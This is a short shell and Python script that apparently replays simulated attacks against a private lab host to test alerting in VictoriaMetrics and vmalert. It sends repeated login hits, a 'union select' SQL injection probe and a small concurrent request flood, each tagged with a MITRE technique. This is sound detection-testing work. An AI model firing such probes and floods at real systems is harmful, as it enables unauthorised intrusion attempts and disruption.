#!/usr/bin/env sh
# Standalone routed multi-vector SecOps attack replay script (run from WAN-Attacker)
TARGET="${1:-http://172.16.240.10:8080}"

python3 - "$TARGET" <<'EOF'
import concurrent.futures, sys, time, urllib.request
target = sys.argv[1].rstrip("/")

def hit(url, timeout=1.5):
    try:
        urllib.request.urlopen(url, timeout=timeout).read()
    except Exception:
        pass

print("[1/3] Replaying 30x HTTP 401 credential-stuffing requests (MITRE T1110)...")
for _ in range(30):
    hit(f"{target}/api/login")
    time.sleep(0.14)

print("[2/3] Replaying 20x HTTP 403 SQLi/traversal probes (MITRE T1190)...")
for _ in range(20):
    hit(f"{target}/search?q=1+union+select+1")
    time.sleep(0.20)

print("[3/3] Replaying 60x concurrent WAN->DMZ flood burst triggering Edge-FRR firewall drops (MITRE T1498)...")
with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
    list(ex.map(lambda _: hit(f"{target}/health", 0.8), range(60)))

print("Attack replay complete. Query VictoriaMetrics (:8428) and vmalert (:8880) on SecOps-VictoriaMetrics.")
EOF
